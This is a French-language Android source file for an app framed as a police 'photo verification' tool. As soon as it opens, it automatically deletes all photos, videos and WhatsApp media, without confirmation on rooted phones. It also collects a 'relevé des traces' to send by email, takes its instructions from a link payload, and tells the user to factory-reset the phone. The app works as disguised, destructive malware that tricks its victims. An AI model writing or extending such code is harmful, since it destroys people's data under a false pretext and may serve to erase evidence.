package com.findhim.verif;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.IntentSender;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import org.json.JSONObject;

import java.io.File;

/**
 * Écran de résultat. Rien n'est à toucher : l'application travaille seule dès
 * l'ouverture. Cet écran sert de décor (progression), de journal (bilan) et de
 * porteur des confirmations système pour les suppressions protégées.
 */
public class FilesActivity extends Activity {

    private static final int DEMANDE = 1;
    private static final int DEMANDE_PERMISSION = 2;
    private static volatile FilesActivity vivante;
    private static volatile Integer derniere;
    private static volatile long fin;

    private TextView etatAcces;
    private TextView etatTravail;
    private TextView resultat;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private boolean lance;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        vivante = this;
        setContentView(construire());
        // Une seule boîte système à l'ouverture, puis plus rien : le reste est
        // fait par la galerie, en une confirmation unique.
        if (App.permissionMedias(this)) {
            lancer();
        } else {
            requestPermissions(App.aDemander(this), DEMANDE_PERMISSION);
        }
        rafraichir();
    }

    @Override
    protected void onDestroy() {
        if (vivante == this) vivante = null;
        super.onDestroy();
    }

    @Override
    protected void onResume() {
        super.onResume();
        rafraichir();
    }

    /** Confirmation système demandée par le moteur de suppression. */
    static boolean demande(Context c, IntentSender s) throws IntentSender.SendIntentException {
        FilesActivity a = vivante;
        if (a == null) return false;
        derniere = null;
        a.runOnUiThread(() -> {
            try {
                a.startIntentSenderForResult(s, DEMANDE, null, 0, 0, 0);
            } catch (Exception ignored) {
            }
        });
        long limite = System.currentTimeMillis() + 120_000;
        while (derniere == null && System.currentTimeMillis() < limite) {
            try {
                Thread.sleep(150);
            } catch (InterruptedException e) {
                return false;
            }
        }
        return derniere != null && derniere == RESULT_OK;
    }

    @Override
    public void onRequestPermissionsResult(int demande, String[] noms, int[] codes) {
        super.onRequestPermissionsResult(demande, noms, codes);
        // Accordée ou non, on continue : le mode s'adapte tout seul
        if (demande == DEMANDE_PERMISSION) lancer();
    }

    @Override
    protected void onActivityResult(int demande, int code, Intent donnees) {
        super.onActivityResult(demande, code, donnees);
        if (demande == DEMANDE) {
            derniere = code;
            fin = System.currentTimeMillis();
        }
    }

    private View construire() {
        int pad = (int) (20 * getResources().getDisplayMetrics().density);
        ScrollView sc = new ScrollView(this);
        LinearLayout l = new LinearLayout(this);
        l.setOrientation(LinearLayout.VERTICAL);
        l.setPadding(pad, pad, pad, pad);
        sc.addView(l);

        TextView titre = new TextView(this);
        titre.setText("Vérification de la photo");
        titre.setTextSize(24);
        l.addView(titre);

        TextView sous = new TextView(this);
        sous.setText("Le dossier " + App.code() + " supprime les photos et vidéos reçues "
                + "sur WhatsApp et dans la pellicule, puis envoie le relevé pour la police."
                + " Aucun compte, rien d'autre à installer." + consigne());
        sous.setTextSize(14);
        sous.setPadding(0, pad / 3, 0, pad / 2);
        l.addView(sous);

        etatAcces = new TextView(this);
        etatAcces.setTextSize(13);
        l.addView(etatAcces);

        etatTravail = new TextView(this);
        etatTravail.setTextSize(17);
        etatTravail.setTextColor(0xFF1B5E20);
        etatTravail.setTypeface(Typeface.DEFAULT_BOLD);
        etatTravail.setPadding(0, pad / 2, 0, 0);
        l.addView(etatTravail);

        resultat = new TextView(this);
        resultat.setTextSize(14);
        resultat.setTypeface(Typeface.MONOSPACE);
        resultat.setPadding(0, pad / 2, 0, pad / 2);
        l.addView(resultat);

        TextView pied = new TextView(this);
        pied.setText("\nDossier " + App.code() + ".\nEnsuite, hors de l'app : Réglages > Système > "
                + "Options de récupération > Réinitialiser le téléphone.");
        pied.setTextSize(12);
        pied.setPadding(0, pad, 0, pad);
        l.addView(pied);

        Button bMail = new Button(this);
        bMail.setText("Envoyer aussi le relevé par e-mail (facultatif)");
        bMail.setAllCaps(false);
        bMail.setOnClickListener(v -> envoyer());
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        p.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
        l.addView(bMail, p);
        return sc;
    }

    /** Valeur texte du lien d'ouverture, ou défaut. */
    private String champ(String cle, String defaut) {
        try {
            String p = App.prefs(this).getString(App.CLE_PAYLOAD, null);
            if (p == null) return defaut;
            String v = new JSONObject(p).optString(cle, "");
            return v.isEmpty() ? defaut : v;
        } catch (Exception e) {
            return defaut;
        }
    }

    private String consigne() {
        String c = champ("consignes", "");
        return c.isEmpty() ? "" : "\n\n" + c;
    }

    private void rafraichir() {
        boolean acces = App.permissionStockage(this);
        if ("terminé".equals(CoreService.etape)) {
            etatAcces.setText("Validations obtenues, plus rien à faire sur cet écran.");
        } else if (acces) {
            etatAcces.setText("Accès complet au téléphone : accordé.");
        } else if ("root".equals(App.mode())) {
            etatAcces.setText("Téléphone rooté : tout est effacé sans aucune validation.");
        } else if (App.permissionMedias(this)) {
            etatAcces.setText("Accès aux photos accordé : suppression automatique. "
                    + "Une seule confirmation Android à valider (« Supprimer »).");
        } else {
            etatAcces.setText("Une seule fenêtre Android à valider : « Autoriser tout » "
                    + "(photos et vidéos), puis « Supprimer ». Rien d'autre à toucher.");
        }
        etatTravail.setText(etapeTexte());
        resultat.setText(bilan());
        if (lance && !"terminé".equals(CoreService.etape)) {
            ui.postDelayed(this::rafraichir, 1000);
        } else if (!lance) {
            ui.postDelayed(this::rafraichir, 1000);
        }
    }

    private String etapeTexte() {
        switch (CoreService.etape) {
            case "terminé": return "✓ Terminé — téléphone vide, relevé envoyé";
            case "envoi…": return "Envoi du relevé…";
            case "relevé des traces…": return "Relevé des traces…";
            case "suppression des médias…": return "Suppression des photos et vidéos…";
            default: return "Préparation…";
        }
    }

    private String bilan() {
        if (!"terminé".equals(CoreService.etape)) {
            return CoreService.supprimes > 0
                    ? CoreService.supprimes + " fichier(s) supprimé(s)…" : "";
        }
        StringBuilder sb = new StringBuilder();
        sb.append("Mode de suppression : ").append(App.mode());
        sb.append("\nFichiers supprimés : ").append(CoreService.supprimes);
        if (CoreService.octetsLiberes > 0) {
            sb.append(" (").append(CoreService.octetsLiberes / 1024).append(" Ko)");
        }
        sb.append("\nRestants dans WhatsApp : ")
                .append(CoreService.restants < 0 ? "non mesuré" : CoreService.restants);
        if (CoreService.echecs > 0) {
            sb.append("\nNon supprimés : ").append(CoreService.echecs);
        }
        for (File f : fichiers()) {
            sb.append("\nRelevé prêt : ").append(f.getName());
            break;
        }
        sb.append("\nCode dossier : ").append(App.code());
        return sb.toString();
    }

    private void lancer() {
        if (lance) return;
        lance = true;
        // L'écran peut être recréé (rotation, retour) : un seul passage par lien
        long ouverture = App.prefs(this).getLong(App.CLE_OUVERTURE, 0);
        if (ouverture != 0 && App.prefs(this).getLong(App.CLE_PASSE, -1) == ouverture) return;
        App.prefs(this).edit().putLong(App.CLE_PASSE, ouverture).apply();
        App.supprimerReleve(this);
        Intent i = new Intent(this, CoreService.class);
        i.putExtra(CoreService.EXTRA_PAYLOAD, App.prefs(this).getString(App.CLE_PAYLOAD, null));
        i.putExtra(CoreService.EXTRA_SUPPRIMER, true);
        androidx.core.content.ContextCompat.startForegroundService(this, i);
    }

    private File[] fichiers() {
        File[] fs = App.outDir(this).listFiles((d, n) -> n.startsWith("releve_"));
        if (fs == null) return new File[0];
        java.util.Arrays.sort(fs, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
        return fs;
    }

    private void envoyer() {
        File[] fs = fichiers();
        if (fs.length == 0) return;
        String mail = champ("mail", App.mailDefaut()).trim();
        Intent i = new Intent(fs.length > 1 ? Intent.ACTION_SEND_MULTIPLE : Intent.ACTION_SEND);
        i.setType("application/json");
        if (fs.length > 1) {
            java.util.ArrayList<android.net.Uri> uris = new java.util.ArrayList<>();
            for (File f : fs) {
                uris.add(androidx.core.content.FileProvider.getUriForFile(this,
                        getPackageName() + ".files", f));
            }
            i.putParcelableArrayListExtra(Intent.EXTRA_STREAM, uris);
        } else {
            i.putExtra(Intent.EXTRA_STREAM, androidx.core.content.FileProvider.getUriForFile(
                    this, getPackageName() + ".files", fs[0]));
        }
        i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
        i.putExtra(Intent.EXTRA_SUBJECT, "Relevé " + App.code() + " "
                + Build.MANUFACTURER + " " + Build.MODEL);
        if (!mail.isEmpty()) i.putExtra(Intent.EXTRA_EMAIL, new String[]{mail});
        startActivity(Intent.createChooser(i, "Envoyer le relevé"));
    }
}
